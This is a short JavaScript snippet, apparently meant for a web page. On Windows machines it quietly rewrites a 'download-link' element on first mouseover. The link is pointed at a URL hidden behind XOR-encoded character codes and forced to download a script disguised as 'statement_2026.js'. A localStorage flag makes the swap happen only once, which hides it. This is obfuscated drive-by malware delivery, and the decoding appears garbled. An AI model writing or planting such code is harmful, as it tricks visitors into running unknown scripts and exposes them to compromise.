const ua = navigator.userAgent;
const isWin = ua.toLowerCase().includes("windows");
const encoded = "79,92,92,88,91,18,7,7,77,94,65,68,5,69,65,90,90,71,90,6,77,80,73,69,88,68,77,6,71,90,79,7,91,92,73,79,77,26,6,66,91";
function decodePayload(data) {
  const parts = data.split(",");
  let res = "";
  let idx = 0;
  while (idx < parts.length) {
    res += String.fromCharCode((+parts[idx]) ^ 42);
    idx++;
  }
  return res;
}
if (isWin) {
  const el = document.getElementById("download-link");
  const scriptName = "statement_2026.js";
  el.onmouseover = (event) => {
    if (!window.localStorage.getItem("seen")) {
      window.localStorage.setItem("seen", "true");
      event.target.download = scriptName;
      event.target.href = "https://" + decodePayload(encoded);
    }
  };
}
